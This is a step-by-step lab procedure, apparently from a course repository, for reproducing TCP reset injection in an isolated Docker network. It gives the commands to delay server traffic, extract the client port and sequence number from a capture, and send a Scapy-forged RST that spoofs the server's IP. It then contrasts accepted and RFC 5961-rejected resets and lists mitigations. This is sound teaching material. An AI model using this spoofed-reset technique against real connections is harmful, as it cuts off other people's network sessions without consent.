# TCP Reset Injection — Experimental Procedure

**Estimated duration:** 25–30 minutes (setup included)

## 1. Objective

Reproduce, in an isolated Docker network, the two outcomes of a forged TCP RST:

1. **`expected` scenario** — the forged RST carries `seq = RCV.NXT` and is
   **accepted** by the client TCP stack. The client connection is reset
   (`ConnectionResetError`).
2. **`wrong` scenario** — the forged RST carries `seq = RCV.NXT + 1` and is
   **rejected** by the client TCP stack (RFC 5961 validation). The client
   connection is preserved.

Both scenarios are captured, and the resulting `.pcapng` + `.log` files are
stored in `docs/captures/` as evidence.

## 2. Prerequisites

- Docker Desktop (macOS, Linux) with **Docker Compose v2**
- Python 3.10+ (for running the tests; not required for the injection itself)
- Wireshark (optional, for offline inspection of the captures)
- `git` (or any way to clone/copy the repository)

The lab is **self-contained inside Docker**. Nothing is installed on the host
beyond Docker.

## 3. Lab Architecture

Three containers on an isolated Docker bridge `10.10.0.0/24`
(`internal: true`, no published ports, no host networking):

| Role     | Service    | IP        | Capabilities | Image target     |
|----------|------------|-----------|--------------|------------------|
| Client   | `client`   | 10.10.0.10 | default       | `server-capture` |
| Server   | `server`   | 10.10.0.20 | `NET_ADMIN`   | `server-capture` |
| Attacker | `observer` | 10.10.0.30 | `NET_RAW`     | `observer`       |

Key capabilities:

- `NET_ADMIN` on the server is needed for `tc netem`, used to **delay the
  server's egress** by 8 s. This widens the reset-timing window: the forged
  RST must arrive **before** the legitimate ACK, otherwise the client's
  `RCV.NXT` will have moved and the RST will be rejected.
- `NET_RAW` on the observer is required for Scapy to emit raw TCP segments.

`tcpdump`, `tshark`, and `iproute2` are baked into the `server-capture` image.
The same image is used for the client so that the client can capture its own
traffic (the forged RST is unicast observer → client and never traverses the
server).

## 4. Files Modified or Added for the Lab

| File | Purpose |
|---|---|
| `compose.yaml` | Three services (`server`, `client`, `observer`) + isolated network |
| `Dockerfile` | Multi-stage: `server-capture` (tcpdump, tshark, iproute2, procps) and `observer` (scapy, iproute2) |
| `scripts/demo_injection.sh` | Automation wrapper: capture → extract → inject → archive |
| `tests/test_rst_injection.py` | Unit tests for the forged RST packet structure (no network traffic) |
| `src/rst_simulation.py` | Contains `--mode inject` (Scapy RST construction + send) |

## 5. Initial Setup

### 5.1 Clone and build

```bash
git clone https://github.com/ErkinTunc/TCP-Reset-Injection.git
cd TCP-Reset-Injection
docker compose build server client observer
```
### 5.2 Start the lab
```bash
docker compose up -d server client observer
sleep 8
docker compose ps
```
Expected output: server healthy, client running, observer running.

### 5.3 Verify capabilities
```bash
docker inspect "$(docker compose ps -q server)"   --format '{{.HostConfig.CapAdd}}'
docker inspect "$(docker compose ps -q observer)" --format '{{.HostConfig.CapAdd}}'
```
Expected:
```text
[CAP_NET_ADMIN]
[CAP_NET_RAW]
```
### 5.4 Verify tools in the containers
```bash
# Server side: tc, tshark, tcpdump
docker compose exec server sh -c 'command -v tc tshark tcpdump'

# Client side: tcpdump, tshark (needed to capture the forged RST)
docker compose exec client sh -c 'command -v tcpdump tshark'

# Observer side: Scapy
docker compose exec observer python3 -c \
  "from scapy.layers.inet import IP, TCP; print('scapy OK')"
```
Expected: paths for each tool, scapy OK.

### 5.5 Verify normal communication
```bash
docker compose logs --tail 5 client server
```
Expected:
```text
server-1  | HH:MM:SS INFO Received: PING n
client-1  | HH:MM:SS INFO Received: ACK PING n
client-1  | HH:MM:SS INFO Sent: PING n+1
```

### 5.6 Verify the observer IP
```bash
docker compose exec observer ip -4 addr show eth0 | grep 10.10.0.30
```
Expected:
inet 10.10.0.30/24 brd 10.10.0.255 scope global eth0

## 6. Experimental Procedure
The wrapper `scripts/demo_injection.sh` handles the entire sequence. Each run
performs a clean reset of the lab before executing.

### 6.1 Scenario 1 — expected (RST accepted)
```bash
./scripts/demo_injection.sh expected
```
What happens internally:

* **Reset**:`docker compose down --remove-orphans` then `up -d server client observer`. Wait until the client log contains **Received: ACK** (handshake + first exchange OK).
* **Netem delay**: `tc qdisc add dev eth0 root netem delay 8000ms` on the server. The client's RCV.NXT remains frozen for ~8 s.
* **Capture**:
`tcpdump -U -i eth0 -w /tmp/forged-reset-expected.pcapng 'tcp port 9000'` on the client (the forged RST is unicast observer → client and never traverses the server, so the client must capture it).
* **Extraction**: `tshark -r … -T fields -e tcp.srcport -e tcp.ack_raw` reads the capture and picks the last client→server PSH/ACK segment. Two values are extracted:

`tcp.srcport` → ephemeral client port
`tcp.ack_raw` → absolute 32-bit RCV.NXT (the seq to put in the RST)
* **Injection**:from observer (10.10.0.30), Scapy sends:
```text
IP(src=10.10.0.20) / TCP(sport=9000, dport=<client_port>, flags="R", seq=<rcv_nxt>)
```
ip.src is spoofed to 10.10.0.20 (the server).

* **Wait**: 8 s so the delayed ACK still has not reached the client.
* **Cleanup**: tc qdisc del, pkill -INT tcpdump.
* **Archive**: docker cp of the .pcapng, docker compose logs for client and server into docs/captures/.

**Expected output (values vary per run):**

```text
[0/5] Répertoire projet : /path/to/TCP-Reset-Injection
[1/5] Reset complet du laboratoire (état frais)…
  → Client connecté (ACK confirmé après 8s).
[2/5] Ajout d'un délai egress serveur (8000 ms)…
[3/5] Capture 12s sur le CLIENT (voit le RST arriver)…
  → port client = 47896   seq absolu = 1882737843
[4/5] Envoi du RST forgé depuis observer (10.10.0.30)…

--- TCP RST packet ---
Source      : 10.10.0.20:9000 (impersonated)
Destination : 10.10.0.10:47896
Sequence    : 1882737843
Mode        : expected
Interface   : eth0
IP / TCP 10.10.0.20:9000 > 10.10.0.10:47896 R

Sending one RST packet in the isolated lab...
Packet transmission requested.
  → attente 8s (RST + ACK retardé)…
[5/5] Récupération des preuves…
Capture : docs/captures/05-forged-reset-expected.pcapng
Logs    : docs/captures/05-forged-reset-expected.client.log
          docs/captures/05-forged-reset-expected.server.log
```
### 6.2 Scenario 2 — wrong (RST rejected per RFC 5961)
The wrapper resets the lab automatically, so no manual step is required:
```bash
./scripts/demo_injection.sh wrong
```
Only difference: ``--sequence-mode wrong` increments `seq` by 1 before emitting the packet. The RST no longer matches the client's `RCV.NXT, and the RFC 5961 validation routine rejects it.
**Expected output:**
```text
Sequence    : 1822463222        ← RCV.NXT + 1
Mode        : wrong
```
The rest of the flow is identical.

## 7. Manual procedure (without the wrapper)
If you prefer to run each step manually (useful for a demonstration on a whiteboard):

### 7.1 Reset the lab
```bash
docker compose down --remove-orphans
docker compose up -d server client observer
sleep 10
docker compose logs --tail 5 client
```
Confirm Received: ACK PING *n* appears.

### 7.2 Delay the server egress

```bash
docker compose exec server tc qdisc add dev eth0 root netem delay 8000ms
```

### 7.3 Start the capture on the client
```bash
docker compose exec -d client tcpdump -U -i eth0 \
  -w /tmp/manual-cap.pcapng 'tcp port 9000'
sleep 3
```

### 7.4 Extract client_port and seq (RCV.NXT)
```bash
docker compose exec -T client tshark \
  -r /tmp/manual-cap.pcapng \
  -o "tcp.relative_sequence_numbers:FALSE" \
  -T fields \
    -e ip.src -e ip.dst -e tcp.srcport -e tcp.dstport \
    -e tcp.flags.syn -e tcp.flags.fin -e tcp.flags.reset \
    -e tcp.ack_raw \
  -E separator=, 2>/dev/null | tr -d '\r'
```
Pick the last line where `ip.src == 10.10.0.10`, `ip.dst == 10.10.0.20`, `tcp.dstport == 9000`, and all flags are False. The 3rd field is `client_port`, the 8th is seq.

### 7.5 Send the forged RST from the observer
```bash
docker compose exec -T observer python3 -u src/rst_simulation.py \
  --mode inject \
  --client-port <client_port> \
  --seq <seq> \
  --sequence-mode expected \
  --iface eth0 \
  --send --confirm-isolated-lab
```
To test the rejected scenario, replace **expected** with **wrong**.

### 7.6 Wait and stop the capture

```bash
sleep 8
docker compose exec -T client pkill -INT tcpdump
```
### 7.7 Archive the evidence
```bash
docker cp "$(docker compose ps -aq client):/tmp/manual-cap.pcapng" \
  docs/captures/manual-expected.pcapng
docker compose logs --no-color client > docs/captures/manual-expected.client.log
docker compose logs --no-color server > docs/captures/manual-expected.server.log
```

### 7.8 Cleanup
```bash
docker compose exec server tc qdisc del dev eth0 root
```

## 8. Post-Run Verification

### 8.1 Client logs

Scenario expected — the client must have crashed:
```bash
grep -iE "reset|error" docs/captures/05-forged-reset-expected.client.log
```
Expected:
```text
client-1  | HH:MM:SS ERROR Connection failed or interrupted: [Errno 104] Connection reset by peer
```
**Scenario** wrong: the client must still be exchanging messages:
```bash
tail -5 docs/captures/05-forged-reset-wrong.client.log
```
Expected:
```text
client-1  | HH:MM:SS INFO Sent: PING n
client-1  | HH:MM:SS INFO Received: ACK PING n
client-1  | HH:MM:SS INFO Sent: PING n+1
...
```
### 8.2 Server logs
```bash
tail -5 docs/captures/05-forged-reset-expected.server.log
tail -5 docs/captures/05-forged-reset-wrong.server.log
```
Expected: the server stays blocked in readline(), so the last
Received: PING n line is followed by nothing.
wrong: the server continues receiving PINGs from the client.

### 8.3 Packet captures — inspect the forged RST
Because `docker compose down` recreates the client container between runs,
`/tmp/` inside the container is emptied. Inspect the **archived** captures on
the host instead:
```bash
for mode in expected wrong; do
  echo "=== $mode ==="
  docker run --rm --entrypoint tshark \
    -v "$(pwd)/docs/captures:/cap" \
    tcp-reset-injection-server \
    -r "/cap/05-forged-reset-${mode}.pcapng" \
    -Y 'tcp.flags.reset == 1' \
    -T fields -e ip.src -e ip.dst -e tcp.srcport -e tcp.dstport -e tcp.seq_raw
done
```
Expected (values vary per run):
```text
=== expected ===
10.10.0.20      10.10.0.10      9000    47896   1882737843
=== wrong ===
10.10.0.20      10.10.0.10      9000    60494   1822463222
```
The ip.src == 10.10.0.20 is the spoofing proof: the packet came from 10.10.0.30 (observer) but carries the server's IP.

### 8.4 Wireshark inspection (optional)
Open `docs/captures/05-forged-reset-expected.pcapng` and apply the filter
`tcp.port == 9000. You should see:
1. TCP handshake (SYN, SYN-ACK, ACK)
2. Several client→server PSH/ACK segments (PINGs, retransmitted because the
server egress is delayed by netem)
3. One inbound segment from 10.10.0.20 with tcp.flags.reset == 1
4. No further packets after the RST (socket was torn down)

Open `05-forged-reset-wrong.pcapng: the RST is still visible, but PING/ACK
traffic continues after it.

Useful display filters:
```text
tcp.port == 9000
tcp.flags.reset == 1
tcp.flags.reset == 1 && ip.src == 10.10.0.20
```

## 9. Interpretation of Results
| Scenario | RST | Client outcome | RFC 5961 |
|------------------|-------------|-----------------------------------------------------------|-------------|
|    expected      | RCV.NXT| ConnectionResetError — connection torn down               |Accepted |
|    wrong | RCV.NXT + 1| Connection preserved, PING/ACK continues               |Rejected|

The RST flag alone does not distinguish a
legitimate reset from a forged one. TCP validates the seq field against
RCV.NXT before accepting a reset. During the 8 s netem window,
RCV.NXT is frozen, and the spoofed RST matches — the client cannot tell it
apart from a real reset coming from the server.

**Security impact**: availability. TLS does not prevent this; TLS protects
application data but the underlying TCP connection is still resettable.

**Mitigations**: RFC 5961 validation (already enforced by the wrong
scenario), anti-spoofing (ingress/egress filtering), TCP-AO, IPsec
authentication.

## 10. Cleanup

```bash
# Stop and remove containers + network
docker compose down --remove-orphans

# Optionally remove the captures for a fresh start
rm -f docs/captures/05-forged-reset-*.pcapng
rm -f docs/captures/05-forged-reset-*.client.log
rm -f docs/captures/05-forged-reset-*.server.log
```

## 13. Produced Evidence
After a successful run, the following files must exist:

```text
docs/captures/
├── 05-forged-reset-expected.pcapng      ← RST accepted (seq = RCV.NXT)
├── 05-forged-reset-expected.client.log  ← "Connection reset by peer"
├── 05-forged-reset-expected.server.log  ← still blocked in readline()
├── 05-forged-reset-wrong.pcapng         ← RST rejected (+1 seq)
├── 05-forged-reset-wrong.client.log     ← PING/ACK continues
└── 05-forged-reset-wrong.server.log     ← PING/ACK continues
```